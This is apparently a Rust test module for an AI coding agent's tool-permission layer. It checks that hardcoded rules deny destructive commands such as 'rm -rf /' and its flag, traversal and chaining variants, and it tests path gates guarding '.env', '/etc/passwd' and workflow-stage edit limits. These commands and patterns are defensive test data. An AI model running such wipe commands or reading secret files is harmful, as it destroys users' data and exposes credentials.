        t("rm . -rf").is_deny();
        t("rm ./ -rf").is_deny();
        t("rm . -r -f").is_deny();
        t("rm .. -rf").is_deny();
        t("rm ../ -rf").is_deny();
        t("rm .. -r -f").is_deny();
        // Trailing flags in chained commands
        t("ls && rm / -rf").is_deny();
        t("echo hello; rm ~ -rf").is_deny();
        // Safe paths with trailing flags should NOT be blocked
        t("rm ./build -rf")
            .mode(ToolPermissionMode::Allow)
            .is_allow();
        t("rm /tmp/test -rf")
            .mode(ToolPermissionMode::Allow)
            .is_allow();
        t("rm ~/Documents -rf")
            .mode(ToolPermissionMode::Allow)
            .is_allow();
    }

    #[test]
    fn hardcoded_blocks_rm_with_flag_equals_value() {
        // --flag=value syntax should not bypass the rules
        t("rm --no-preserve-root=yes -rf /").is_deny();
        t("rm --no-preserve-root=yes --recursive --force /").is_deny();
        t("rm -rf --no-preserve-root=yes /").is_deny();
        t("rm --interactive=never -rf /").is_deny();
        t("rm --no-preserve-root=yes -rf ~").is_deny();
        t("rm --no-preserve-root=yes -rf .").is_deny();
        t("rm --no-preserve-root=yes -rf ..").is_deny();
        t("rm --no-preserve-root=yes -rf $HOME").is_deny();
        // --flag (without =value) should also not bypass the rules
        t("rm -rf --no-preserve-root /").is_deny();
        t("rm --no-preserve-root -rf /").is_deny();
        t("rm --no-preserve-root --recursive --force /").is_deny();
        t("rm -rf --no-preserve-root ~").is_deny();
        t("rm -rf --no-preserve-root .").is_deny();
        t("rm -rf --no-preserve-root ..").is_deny();
        t("rm -rf --no-preserve-root $HOME").is_deny();
        // Trailing --flag=value after path
        t("rm / --no-preserve-root=yes -rf").is_deny();
        t("rm ~ -rf --no-preserve-root=yes").is_deny();
        // Trailing --flag (without =value) after path
        t("rm / -rf --no-preserve-root").is_deny();
        t("rm ~ -rf --no-preserve-root").is_deny();
        // Safe paths with --flag=value should NOT be blocked
        t("rm --no-preserve-root=yes -rf ./build")
            .mode(ToolPermissionMode::Allow)
            .is_allow();
        t("rm --interactive=never -rf /tmp/test")
            .mode(ToolPermissionMode::Allow)
            .is_allow();
        // Safe paths with --flag (without =value) should NOT be blocked
        t("rm --no-preserve-root -rf ./build")
            .mode(ToolPermissionMode::Allow)
            .is_allow();
    }

    #[test]
    fn hardcoded_blocks_rm_with_path_traversal() {
        // Traversal to root via ..
        t("rm -rf /etc/../").is_deny();
        t("rm -rf /tmp/../../").is_deny();
        t("rm -rf /tmp/../..").is_deny();
        t("rm -rf /var/log/../../").is_deny();
        // Root via /./
        t("rm -rf /./").is_deny();
        t("rm -rf /.").is_deny();
        // Double slash (equivalent to /)
        t("rm -rf //").is_deny();
        // Home traversal via ~/./
        t("rm -rf ~/./").is_deny();
        t("rm -rf ~/.").is_deny();
        // Dot traversal via indirect paths
        t("rm -rf ./foo/..").is_deny();
        t("rm -rf ../foo/..").is_deny();
        // Traversal in chained commands
        t("ls && rm -rf /tmp/../../").is_deny();
        t("echo hello; rm -rf /./").is_deny();
        // Traversal cannot be bypassed by global or allow patterns
        t("rm -rf /tmp/../../")
            .global_default(ToolPermissionMode::Allow)
            .is_deny();
        t("rm -rf /./").allow(&[".*"]).is_deny();
        // Safe paths with traversal should still be allowed
        t("rm -rf /tmp/../tmp/foo")
            .mode(ToolPermissionMode::Allow)
            .is_allow();
        t("rm -rf ~/Documents/./subdir")
            .mode(ToolPermissionMode::Allow)
            .is_allow();
    }

    #[test]
    fn hardcoded_blocks_rm_multi_path_with_dangerous_last() {
        t("rm -rf /tmp /").is_deny();
        t("rm -rf /tmp/foo /").is_deny();
        t("rm -rf /var/log ~").is_deny();
        t("rm -rf /safe $HOME").is_deny();
    }

    #[test]
    fn hardcoded_blocks_rm_multi_path_with_dangerous_first() {
        t("rm -rf / /tmp").is_deny();
        t("rm -rf ~ /var/log").is_deny();
        t("rm -rf . /tmp/foo").is_deny();
        t("rm -rf .. /safe").is_deny();
    }

    #[test]
    fn hardcoded_allows_rm_multi_path_all_safe() {
        t("rm -rf /tmp /home/user")
            .mode(ToolPermissionMode::Allow)
            .is_allow();
        t("rm -rf ./build ./dist")
            .mode(ToolPermissionMode::Allow)
            .is_allow();
        t("rm -rf /var/log/app /tmp/cache")
            .mode(ToolPermissionMode::Allow)
            .is_allow();
    }

    #[test]
    fn hardcoded_blocks_rm_multi_path_with_traversal() {
        t("rm -rf /safe /tmp/../../").is_deny();
        t("rm -rf /tmp/../../ /safe").is_deny();
        t("rm -rf /safe /var/log/../../").is_deny();
    }

    #[test]
    fn hardcoded_blocks_user_reported_bypass_variants() {
        // User report: "rm -rf /etc/../" normalizes to "rm -rf /" via path traversal
        t("rm -rf /etc/../").is_deny();
        t("rm -rf /etc/..").is_deny();
        // User report: --no-preserve-root (without =value) should not bypass
        t("rm -rf --no-preserve-root /").is_deny();
        t("rm --no-preserve-root -rf /").is_deny();
        // User report: "rm -rf /*" should be caught (glob expands to all top-level entries)
        t("rm -rf /*").is_deny();
        // Chained with sudo
        t("sudo rm -rf /").is_deny();
        t("sudo rm -rf --no-preserve-root /").is_deny();
        // Traversal cannot be bypassed even with global allow or allow patterns
        t("rm -rf /etc/../")
            .global_default(ToolPermissionMode::Allow)
            .is_deny();
        t("rm -rf /etc/../").allow(&[".*"]).is_deny();
        t("rm -rf --no-preserve-root /")
            .global_default(ToolPermissionMode::Allow)
            .is_deny();
        t("rm -rf --no-preserve-root /").allow(&[".*"]).is_deny();
    }

    #[test]
    fn normalize_path_relative_no_change() {
        assert_eq!(normalize_path("foo/bar"), "foo/bar");
    }

    #[test]
    fn normalize_path_relative_with_curdir() {
        assert_eq!(normalize_path("foo/./bar"), "foo/bar");
    }

    #[test]
    fn normalize_path_relative_with_parent() {
        assert_eq!(normalize_path("foo/bar/../baz"), "foo/baz");
    }

    #[test]
    fn normalize_path_absolute_preserved() {
        assert_eq!(normalize_path("/etc/passwd"), "/etc/passwd");
    }

    #[test]
    fn normalize_path_absolute_with_traversal() {
        assert_eq!(normalize_path("/tmp/../etc/passwd"), "/etc/passwd");
    }

    #[test]
    fn normalize_path_root() {
        assert_eq!(normalize_path("/"), "/");
    }

    #[test]
    fn normalize_path_parent_beyond_root_clamped() {
        assert_eq!(normalize_path("/../../../etc/passwd"), "/etc/passwd");
    }

    #[test]
    fn normalize_path_curdir_only() {
        assert_eq!(normalize_path("."), "");
    }

    #[test]
    fn normalize_path_empty() {
        assert_eq!(normalize_path(""), "");
    }

    #[test]
    fn normalize_path_relative_traversal_above_start() {
        assert_eq!(normalize_path("../../../etc/passwd"), "../../../etc/passwd");
    }

    #[test]
    fn normalize_path_relative_traversal_with_curdir() {
        assert_eq!(normalize_path("../../."), "../..");
    }

    #[test]
    fn normalize_path_relative_partial_traversal_above_start() {
        assert_eq!(normalize_path("foo/../../bar"), "../bar");
    }

    #[test]
    fn most_restrictive_deny_vs_allow() {
        assert!(matches!(
            most_restrictive(
                ToolPermissionDecision::Deny("x".into()),
                ToolPermissionDecision::Allow
            ),
            ToolPermissionDecision::Deny(_)
        ));
    }

    #[test]
    fn most_restrictive_allow_vs_deny() {
        assert!(matches!(
            most_restrictive(
                ToolPermissionDecision::Allow,
                ToolPermissionDecision::Deny("x".into())
            ),
            ToolPermissionDecision::Deny(_)
        ));
    }

    #[test]
    fn most_restrictive_deny_vs_confirm() {
        assert!(matches!(
            most_restrictive(
                ToolPermissionDecision::Deny("x".into()),
                ToolPermissionDecision::Confirm
            ),
            ToolPermissionDecision::Deny(_)
        ));
    }

    #[test]
    fn most_restrictive_confirm_vs_deny() {
        assert!(matches!(
            most_restrictive(
                ToolPermissionDecision::Confirm,
                ToolPermissionDecision::Deny("x".into())
            ),
            ToolPermissionDecision::Deny(_)
        ));
    }

    #[test]
    fn most_restrictive_deny_vs_deny() {
        assert!(matches!(
            most_restrictive(
                ToolPermissionDecision::Deny("a".into()),
                ToolPermissionDecision::Deny("b".into())
            ),
            ToolPermissionDecision::Deny(_)
        ));
    }

    #[test]
    fn most_restrictive_confirm_vs_allow() {
        assert_eq!(
            most_restrictive(
                ToolPermissionDecision::Confirm,
                ToolPermissionDecision::Allow
            ),
            ToolPermissionDecision::Confirm
        );
    }

    #[test]
    fn most_restrictive_allow_vs_confirm() {
        assert_eq!(
            most_restrictive(
                ToolPermissionDecision::Allow,
                ToolPermissionDecision::Confirm
            ),
            ToolPermissionDecision::Confirm
        );
    }

    #[test]
    fn most_restrictive_allow_vs_allow() {
        assert_eq!(
            most_restrictive(ToolPermissionDecision::Allow, ToolPermissionDecision::Allow),
            ToolPermissionDecision::Allow
        );
    }

    #[test]
    fn decide_permission_for_path_no_dots_early_return() {
        // When the path has no `.` or `..`, normalize_path returns the same string,
        // so decide_permission_for_path returns the raw decision directly.
        let settings = test_agent_settings(ToolPermissions {
            default: ToolPermissionMode::Confirm,
            tools: Default::default(),
        });
        let decision = decide_permission_for_path(EditFileTool::NAME, "src/main.rs", &settings);
        assert_eq!(decision, ToolPermissionDecision::Confirm);
    }

    #[test]
    fn decide_permission_for_path_traversal_triggers_deny() {
        let deny_regex = CompiledRegex::new("/etc/passwd", false).unwrap();
        let mut tools = collections::HashMap::default();
        tools.insert(
            Arc::from(EditFileTool::NAME),
            ToolRules {
                default: Some(ToolPermissionMode::Allow),
                always_allow: vec![],
                always_deny: vec![deny_regex],
                always_confirm: vec![],
                invalid_patterns: vec![],
            },
        );
        let settings = test_agent_settings(ToolPermissions {
            default: ToolPermissionMode::Confirm,
            tools,
        });

        let decision =
            decide_permission_for_path(EditFileTool::NAME, "/tmp/../etc/passwd", &settings);
        assert!(
            matches!(decision, ToolPermissionDecision::Deny(_)),
            "expected Deny for traversal to /etc/passwd, got {:?}",
            decision
        );
    }

    #[test]
    fn normalize_path_collapses_dot_segments() {
        assert_eq!(
            normalize_path("src/../.zed/settings.json"),
            ".zed/settings.json"
        );
        assert_eq!(normalize_path("a/b/../c"), "a/c");
        assert_eq!(normalize_path("a/./b/c"), "a/b/c");
        assert_eq!(normalize_path("a/b/./c/../d"), "a/b/d");
        assert_eq!(normalize_path(".zed/settings.json"), ".zed/settings.json");
        assert_eq!(normalize_path("a/b/c"), "a/b/c");
    }

    #[test]
    fn normalize_path_handles_multiple_parent_dirs() {
        assert_eq!(normalize_path("a/b/c/../../d"), "a/d");
        assert_eq!(normalize_path("a/b/c/../../../d"), "d");
    }

    fn path_perm(
        tool: &str,
        input: &str,
        deny: &[&str],
        allow: &[&str],
        confirm: &[&str],
    ) -> ToolPermissionDecision {
        let mut tools = collections::HashMap::default();
        tools.insert(
            Arc::from(tool),
            ToolRules {
                default: None,
                always_allow: allow
                    .iter()
                    .map(|p| {
                        CompiledRegex::new(p, false)
                            .unwrap_or_else(|| panic!("invalid regex: {p:?}"))
                    })
                    .collect(),
                always_deny: deny
                    .iter()
                    .map(|p| {
                        CompiledRegex::new(p, false)
                            .unwrap_or_else(|| panic!("invalid regex: {p:?}"))
                    })
                    .collect(),
                always_confirm: confirm
                    .iter()
                    .map(|p| {
                        CompiledRegex::new(p, false)
                            .unwrap_or_else(|| panic!("invalid regex: {p:?}"))
                    })
                    .collect(),
                invalid_patterns: vec![],
            },
        );
        let permissions = ToolPermissions {
            default: ToolPermissionMode::Confirm,
            tools,
        };
        let raw_decision = ToolPermissionDecision::from_input(
            tool,
            &[input.to_string()],
            &permissions,
            ShellKind::Posix,
        );

        let simplified = normalize_path(input);
        if simplified == input {
            return raw_decision;
        }

        let simplified_decision =
            ToolPermissionDecision::from_input(tool, &[simplified], &permissions, ShellKind::Posix);

        most_restrictive(raw_decision, simplified_decision)
    }

    #[test]
    fn decide_permission_for_path_denies_traversal_to_denied_dir() {
        let decision = path_perm(
            "copy_path",
            "src/../.zed/settings.json",
            &["^\\.zed/"],
            &[],
            &[],
        );
        assert!(matches!(decision, ToolPermissionDecision::Deny(_)));
    }

    #[test]
    fn decide_permission_for_path_confirms_traversal_to_confirmed_dir() {
        let decision = path_perm(
            "copy_path",
            "src/../.zed/settings.json",
            &[],
            &[],
            &["^\\.zed/"],
        );
        assert!(matches!(decision, ToolPermissionDecision::Confirm));
    }

    #[test]
    fn decide_permission_for_path_allows_when_no_traversal_issue() {
        let decision = path_perm("copy_path", "src/main.rs", &[], &["^src/"], &[]);
        assert!(matches!(decision, ToolPermissionDecision::Allow));
    }

    #[test]
    fn decide_permission_for_path_most_restrictive_wins() {
        let decision = path_perm(
            "copy_path",
            "allowed/../.zed/settings.json",
            &["^\\.zed/"],
            &["^allowed/"],
            &[],
        );
        assert!(matches!(decision, ToolPermissionDecision::Deny(_)));
    }

    #[test]
    fn decide_permission_for_path_dot_segment_only() {
        let decision = path_perm(
            "delete_path",
            "./.zed/settings.json",
            &["^\\.zed/"],
            &[],
            &[],
        );
        assert!(matches!(decision, ToolPermissionDecision::Deny(_)));
    }

    #[test]
    fn decide_permission_for_path_no_change_when_already_simple() {
        // When path has no `.` or `..` segments, behavior matches decide_permission_from_settings
        let decision = path_perm("copy_path", ".zed/settings.json", &["^\\.zed/"], &[], &[]);
        assert!(matches!(decision, ToolPermissionDecision::Deny(_)));
    }

    #[test]
    fn decide_permission_for_path_raw_deny_still_works() {
        // Even without traversal, if the raw path itself matches deny, it's denied
        let decision = path_perm("copy_path", "secret/file.txt", &["^secret/"], &[], &[]);
        assert!(matches!(decision, ToolPermissionDecision::Deny(_)));
    }

    #[test]
    fn decide_permission_for_path_denies_edit_file_traversal_to_dotenv() {
        let decision = path_perm(EditFileTool::NAME, "src/../.env", &["^\\.env"], &[], &[]);
        assert!(matches!(decision, ToolPermissionDecision::Deny(_)));
    }

    fn ready_at_verify_progress(worktree: &Path) -> String {
        std::fs::create_dir_all(worktree.join(".git")).unwrap();
        let plan_dir = worktree.join("plans");
        std::fs::create_dir_all(&plan_dir).unwrap();
        let plan = plan_dir.join("progress.json");
        let state = r#"{
            "plan": "GATE_FIXTURE",
            "repo": "zed",
            "done": [
                {"node": "plan", "artifact": "x", "at": ""},
                {"node": "promote", "artifact": "x", "at": ""},
                {"node": "claim", "artifact": "x", "at": ""},
                {"node": "fork", "artifact": "x", "at": ""},
                {"node": "implement", "artifact": "x", "at": ""}
            ],
            "current": "implement",
            "next": ["verify"],
            "blocker": null
        }"#;
        crate::seed_plan_state_for_test(&plan, state);
        plan.to_string_lossy().into_owned()
    }

    #[test]
    fn plan_gate_allows_edits_in_the_plan_worktree() {
        let _store = crate::isolated_plan_store_for_test();
        let worktree = tempfile::tempdir().unwrap();
        let plan_path = ready_at_verify_progress(worktree.path());
        let target = worktree
            .path()
            .join("plans")
            .join("VERIFY_run-2026-11-17.md");
        let inputs = vec![target.to_string_lossy().into_owned()];

        assert!(plan_gate("write_file", acp::ToolKind::Edit, &inputs, Some(&plan_path)).is_none());
    }

    /// The Layer-2 gate derives from the plan store: with no `progress.json`
    /// file anywhere on disk (the Phase 2 fixture only seeds the store), the
    /// gate still denies a mutation at a non-implement node and allows one at
    /// `implement`. Falsifying condition for Phase 3: a gate that needed a
    /// `progress.json` file on disk would fall through (or deny wrongly).
    #[test]
    fn plan_gate_works_without_a_progress_json_file_on_disk() {
        let _store = crate::isolated_plan_store_for_test();
        let plan_worktree = tempfile::tempdir().unwrap();
        let code_worktree = tempfile::tempdir().unwrap();
        std::fs::create_dir_all(code_worktree.path().join(".git")).unwrap();
        let target = code_worktree.path().join("src").join("main.rs");
        let inputs = vec![target.to_string_lossy().into_owned()];

        // Next = verify (not implement): the edit is denied.
        let plan_path = ready_at_verify_progress(plan_worktree.path());
        assert!(
            !plan_worktree
                .path()
                .join("plans")
                .join("progress.json")
                .exists(),
            "the fixture must not create a progress.json file on disk"
        );
        assert!(matches!(
            plan_gate("write_file", acp::ToolKind::Edit, &inputs, Some(&plan_path)),
            Some(ToolPermissionDecision::Deny(_))
        ));

        // Next = implement: the edit is allowed, still with no file on disk.
        let plan_path = ready_at(plan_worktree.path(), &["plan", "promote", "claim", "fork"]);
        assert!(
            !plan_worktree
                .path()
                .join("plans")
                .join("progress.json")
                .exists()
        );
        assert!(plan_gate("write_file", acp::ToolKind::Edit, &inputs, Some(&plan_path)).is_none());
    }

    #[test]
    fn plan_gate_still_denies_edits_in_the_code_worktree() {
        let _store = crate::isolated_plan_store_for_test();
        let plan_worktree = tempfile::tempdir().unwrap();
        let code_worktree = tempfile::tempdir().unwrap();
        std::fs::create_dir_all(code_worktree.path().join(".git")).unwrap();
        let plan_path = ready_at_verify_progress(plan_worktree.path());
        let target = code_worktree.path().join("src").join("main.rs");
        let inputs = vec![target.to_string_lossy().into_owned()];

        assert!(matches!(
            plan_gate("write_file", acp::ToolKind::Edit, &inputs, Some(&plan_path)),
            Some(ToolPermissionDecision::Deny(_))
        ));
    }

    #[test]
    fn plan_gate_still_denies_git_operations() {
        let _store = crate::isolated_plan_store_for_test();
        let worktree = tempfile::tempdir().unwrap();
        let plan_path = ready_at_verify_progress(worktree.path());
        let inputs = vec!["operation:commit protected:false".to_string()];

        assert!(matches!(
            plan_gate("git", acp::ToolKind::Execute, &inputs, Some(&plan_path)),
            Some(ToolPermissionDecision::Deny(_))
        ));
    }

    #[test]
    fn plan_gate_allows_merge_at_merge_node() {
        let _store = crate::isolated_plan_store_for_test();
        let worktree = tempfile::tempdir().unwrap();
        let plan_path = ready_at(
            worktree.path(),
            &[
                "plan",
                "promote",
                "claim",
                "fork",
                "implement",
                "verify",
                "compile",
                "accept",
            ],
        );
        let inputs = vec!["operation:merge ref:wip/foo protected:true".to_string()];

        assert!(plan_gate("git", acp::ToolKind::Execute, &inputs, Some(&plan_path)).is_none());
    }

    #[test]
    fn plan_gate_allows_wip_branch_push() {
        let _store = crate::isolated_plan_store_for_test();
        let worktree = tempfile::tempdir().unwrap();
        let plan_path = ready_at_verify_progress(worktree.path());
        let inputs = vec!["operation:push ref:wip/graph-gate-push-fix protected:false".to_string()];

        // A wip/<slug> push is the remote compiler's build-enabling fetch, not a
        // source mutation, so the gate falls through even while `verify` is ready.
        assert!(plan_gate("git", acp::ToolKind::Execute, &inputs, Some(&plan_path)).is_none());
    }

    fn ready_at(worktree: &Path, done: &[&str]) -> String {
        std::fs::create_dir_all(worktree.join(".git")).unwrap();
        let plan_dir = worktree.join("plans");
        std::fs::create_dir_all(&plan_dir).unwrap();
        let plan = plan_dir.join("progress.json");
        let done_json: Vec<String> = done
            .iter()
            .map(|node| format!(r#"{{"node": "{node}", "artifact": "x", "at": ""}}"#))
            .collect();
        let state = format!(
            r#"{{"plan": "GATE_FIXTURE", "repo": "zed", "done": [{}], "current": "", "next": [], "blocker": null}}"#,
            done_json.join(",")
        );
        crate::seed_plan_state_for_test(&plan, &state);
        plan.to_string_lossy().into_owned()
    }

    #[test]
    fn edit_refused_before_implement() {
        let _store = crate::isolated_plan_store_for_test();
        let plan_worktree = tempfile::tempdir().unwrap();
        let code_worktree = tempfile::tempdir().unwrap();
        std::fs::create_dir_all(code_worktree.path().join(".git")).unwrap();
        let plan_path = ready_at(plan_worktree.path(), &[]);
        let target = code_worktree.path().join("src").join("main.rs");
        let inputs = vec![target.to_string_lossy().into_owned()];

        assert!(matches!(
            plan_gate("write_file", acp::ToolKind::Edit, &inputs, Some(&plan_path)),
            Some(ToolPermissionDecision::Deny(_))
        ));
    }

    #[test]
    fn edit_allowed_at_implement() {
        let _store = crate::isolated_plan_store_for_test();
        let plan_worktree = tempfile::tempdir().unwrap();
        let code_worktree = tempfile::tempdir().unwrap();
        std::fs::create_dir_all(code_worktree.path().join(".git")).unwrap();
        let plan_path = ready_at(plan_worktree.path(), &["plan", "promote", "claim", "fork"]);
        let target = code_worktree.path().join("src").join("main.rs");
        let inputs = vec![target.to_string_lossy().into_owned()];

        assert!(plan_gate("write_file", acp::ToolKind::Edit, &inputs, Some(&plan_path)).is_none());
    }

    fn ready_at_implement_with_claim(worktree: &Path, claim_id: &str) -> String {
        std::fs::create_dir_all(worktree.join(".git")).unwrap();
        let plan_dir = worktree.join("plans");
        std::fs::create_dir_all(&plan_dir).unwrap();
        let plan = plan_dir.join("progress.json");
        let done_json = ["plan", "promote", "claim", "fork"]
            .iter()
            .map(|node| {
                let artifact = if *node == "claim" { claim_id } else { "x" };
                format!(r#"{{"node": "{node}", "artifact": "{artifact}", "at": ""}}"#)
            })
            .collect::<Vec<_>>()
            .join(",");
        let state = format!(
            r#"{{"plan": "GATE_FIXTURE", "repo": "zed", "done": [{}], "current": "", "next": ["implement"], "blocker": null}}"#,
            done_json
        );
        crate::seed_plan_state_for_test(&plan, &state);
        plan.to_string_lossy().into_owned()
    }

    fn write_claim_ledger(worktree: &Path, id: &str, branch: &str, scope_json: &str) {
        let ledger = format!(
            r#"{{"version": 1, "claims": [{{"id": "{id}", "status": "active", "branch": "{branch}", "scope": {scope_json}}}]}}"#
        );
        std::fs::write(worktree.join("WORKSTREAMS.json"), ledger).unwrap();
    }

    fn code_worktree_on(branch: &str) -> tempfile::TempDir {
        let worktree = tempfile::tempdir().unwrap();
        std::fs::create_dir_all(worktree.path().join(".git")).unwrap();
        std::fs::write(
            worktree.path().join(".git").join("HEAD"),
            format!("ref: refs/heads/{branch}"),
        )
        .unwrap();
        worktree
    }

    #[test]
    fn edit_refused_on_feature() {
        let _store = crate::isolated_plan_store_for_test();
        let plan_worktree = tempfile::tempdir().unwrap();
        write_claim_ledger(
            plan_worktree.path(),
            "claim-a",
            "wip/foo",
            r#"{"crates":["agent"]}"#,
        );
        let plan_path = ready_at_implement_with_claim(plan_worktree.path(), "claim-a");
        let code_worktree = code_worktree_on("feature");
        let target = code_worktree
            .path()
            .join("crates")
            .join("agent")
            .join("src")
            .join("a.rs");
        let inputs = vec![target.to_string_lossy().into_owned()];

        assert!(matches!(
            plan_gate("write_file", acp::ToolKind::Edit, &inputs, Some(&plan_path)),
            Some(ToolPermissionDecision::Deny(_))
        ));
    }

    #[test]
    fn edit_refused_on_foreign_wip_branch() {
        let _store = crate::isolated_plan_store_for_test();
        let plan_worktree = tempfile::tempdir().unwrap();
        write_claim_ledger(
            plan_worktree.path(),
            "claim-a",
            "wip/foo",
            r#"{"crates":["agent"]}"#,
        );
        let plan_path = ready_at_implement_with_claim(plan_worktree.path(), "claim-a");
        let code_worktree = code_worktree_on("wip/other");
        let target = code_worktree
            .path()
            .join("crates")
            .join("agent")
            .join("src")
            .join("a.rs");
        let inputs = vec![target.to_string_lossy().into_owned()];

        assert!(matches!(
            plan_gate("write_file", acp::ToolKind::Edit, &inputs, Some(&plan_path)),
            Some(ToolPermissionDecision::Deny(_))
        ));
    }

    #[test]
    fn edit_refused_outside_claim() {
        let _store = crate::isolated_plan_store_for_test();
        let plan_worktree = tempfile::tempdir().unwrap();
        write_claim_ledger(
            plan_worktree.path(),
            "claim-a",
            "wip/foo",
            r#"{"crates":["agent"]}"#,
        );
        let plan_path = ready_at_implement_with_claim(plan_worktree.path(), "claim-a");
        let code_worktree = code_worktree_on("wip/foo");
        let target = code_worktree
            .path()
            .join("crates")
            .join("project")
            .join("src")
            .join("x.rs");
        let inputs = vec![target.to_string_lossy().into_owned()];

        assert!(matches!(
            plan_gate("write_file", acp::ToolKind::Edit, &inputs, Some(&plan_path)),
            Some(ToolPermissionDecision::Deny(_))
        ));
    }

    #[test]
    fn edit_allowed_on_own_wip_branch_within_claim() {
        let _store = crate::isolated_plan_store_for_test();
        let plan_worktree = tempfile::tempdir().unwrap();
        write_claim_ledger(
            plan_worktree.path(),
            "claim-a",
            "wip/foo",
            r#"{"crates":["agent"]}"#,
        );
        let plan_path = ready_at_implement_with_claim(plan_worktree.path(), "claim-a");
        let code_worktree = code_worktree_on("wip/foo");
        let target = code_worktree
            .path()
            .join("crates")
            .join("agent")
            .join("src")
            .join("a.rs");
        let inputs = vec![target.to_string_lossy().into_owned()];

        assert!(plan_gate("write_file", acp::ToolKind::Edit, &inputs, Some(&plan_path)).is_none());
    }

    #[test]
    fn role_switch_gate_requires_a_switch_before_mutating() {
        let plan_path = Some("plans/any/progress.json");

        // Mutating kinds need a successful `switch_role` this turn.
        assert!(role_switch_gate(plan_path, false, acp::ToolKind::Edit).is_some());
        assert!(role_switch_gate(plan_path, false, acp::ToolKind::Delete).is_some());
        assert!(role_switch_gate(plan_path, false, acp::ToolKind::Move).is_some());

        // Once switched, and for non-mutating kinds, the gate falls through.
        assert!(role_switch_gate(plan_path, true, acp::ToolKind::Edit).is_none());
        assert!(role_switch_gate(plan_path, false, acp::ToolKind::Other).is_none());
        assert!(role_switch_gate(plan_path, false, acp::ToolKind::Execute).is_none());

        // No plan → never gated (a fresh/scratch thread is unblocked).
        assert!(role_switch_gate(None, false, acp::ToolKind::Edit).is_none());
    }

    #[test]
    fn driver_delegation_gate_refuses_driver_mutation_but_not_subagents() {
        let plan_path = Some("plans/any/progress.json");

        // The driver (not a sub-agent) may not mutate files itself — it must
        // delegate to a role-scoped sub-agent.
        assert!(
            driver_delegation_gate(plan_path, false, "edit_file", acp::ToolKind::Edit).is_some()
        );
        assert!(
            driver_delegation_gate(plan_path, false, "delete_path", acp::ToolKind::Delete)
                .is_some()
        );
        assert!(
            driver_delegation_gate(plan_path, false, "move_path", acp::ToolKind::Move).is_some()
        );

        // A sub-agent may mutate (its role allowlist scopes its tools).
        assert!(
            driver_delegation_gate(plan_path, true, "edit_file", acp::ToolKind::Edit).is_none()
        );

        // Non-mutating kinds, a non-terminal Execute tool, and a missing plan
        // fall through.
        assert!(
            driver_delegation_gate(plan_path, false, "read_file", acp::ToolKind::Other).is_none()
        );
        assert!(driver_delegation_gate(plan_path, false, "git", acp::ToolKind::Execute).is_none());
        assert!(driver_delegation_gate(None, false, "edit_file", acp::ToolKind::Edit).is_none());

        // `terminal` with an unreadable progress.json (the fake path above)
        // falls through — no node, no delegation target.
        assert!(
            driver_delegation_gate(plan_path, false, "terminal", acp::ToolKind::Execute).is_none()
        );
    }

    #[test]
    fn driver_delegation_gate_blocks_driver_terminal_on_delegate_only_nodes() {
        let _store = crate::isolated_plan_store_for_test();
        let worktree = tempfile::tempdir().unwrap();

        // `terminal` is the driver's deterministic-action tool only on
        // claim/fork/verify/compile and the human gates; on the delegate-only
        // nodes it is a shell-edit bypass and is refused.
        let plan_path = ready_at(worktree.path(), &[]); // next = plan
        assert!(
            driver_delegation_gate(Some(&plan_path), false, "terminal", acp::ToolKind::Execute)
                .is_some()
        );

        let plan_path = ready_at(worktree.path(), &["plan", "promote"]); // next = claim
        assert!(
            driver_delegation_gate(Some(&plan_path), false, "terminal", acp::ToolKind::Execute)
                .is_none()
        );

        let plan_path = ready_at(worktree.path(), &["plan", "promote", "claim", "fork"]); // next = implement
        assert!(
            driver_delegation_gate(Some(&plan_path), false, "terminal", acp::ToolKind::Execute)
                .is_some()
        );
    }

    #[test]
    fn null_input_guard_flags_degenerate_path_and_truncated_calls() {
        assert!(null_input_guard(&serde_json::json!({"path": null})).is_some());
        assert!(null_input_guard(&serde_json::json!({"": null})).is_some());
        assert!(
            null_input_guard(&serde_json::json!({"path": "src/main.rs", "content": "x"})).is_none()
        );
        assert!(null_input_guard(&serde_json::json!("not-an-object")).is_none());
    }
}
